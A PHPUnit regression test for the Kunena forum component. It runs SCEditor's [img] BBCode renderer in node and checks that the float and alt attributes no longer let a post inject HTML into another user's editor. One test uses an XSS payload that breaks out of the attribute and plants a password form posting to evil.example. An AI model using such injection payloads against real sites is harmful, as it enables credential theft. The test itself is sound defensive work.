<?php

/**
 * Kunena Component
 *
 * Regression test: the place (float) and the text (alt) of [img] went into the page of SCEditor as they were written: a post put a form
 * of its own into the editor of who quoted or edited it. Only the unminified script, which the debug mode of Kunena loads, has them.
 *
 * @package         Kunena.Tests
 * @license         https://www.gnu.org/copyleft/gpl.html GNU/GPL
 **/

namespace Kunena\Tests\Unit\Js;

use PHPUnit\Framework\TestCase;

class SceditorImageXssTest extends TestCase
{
    private const SCRIPT = __DIR__ . '/../../../src/media/kunena/core/js/dev/sceditor/bbcode.js';

    private function html(array $attributes): string
    {
        exec('node --version 2>&1', $out, $rc);

        if ($rc !== 0) {
            $this->markTestSkipped('node is not available.');
        }

        // The function of the script which makes the HTML of [img].
        $this->assertSame(1, preg_match('/\n\t\timg: \{.*?\n\t\t\thtml: (function \(token, attrs, content\) \{.*?\n\t\t\t\})/s', str_replace("\r", '', file_get_contents(self::SCRIPT)), $m));

        $code = 'const escapeEntities = (s) => String(s).replace(/&/g, "&amp;").replace(/</g, "&lt;").replace(/"/g, "&quot;"), escapeUriScheme = (s) => s;'
            . 'console.log((' . $m[1] . ')({}, JSON.parse(process.argv[1]), "https://example.org/a.png"));';
        $proc = proc_open(['node', '-e', $code, json_encode($attributes)], [1 => ['pipe', 'w'], 2 => ['pipe', 'w']], $pipes);
        $html = trim(stream_get_contents($pipes[1]));
        proc_close($proc);

        return $html;
    }

    public function testThePlaceAndTheTextBringNoHtml(): void
    {
        $evil = 'left"><form action=//evil.example><input name=password>';

        $this->assertStringNotContainsString('<form', $this->html(['float' => $evil]));
        $this->assertStringNotContainsString('<form', $this->html(['alt' => $evil]));
    }

    public function testThePlacesOfTheDialogStay(): void
    {
        $this->assertSame('<img style="float:left;" alt="A cat" src="https://example.org/a.png" />', $this->html(['float' => 'left', 'alt' => 'A cat']));
        $this->assertStringContainsString('float:right;', $this->html(['float' => 'right']));
    }
}
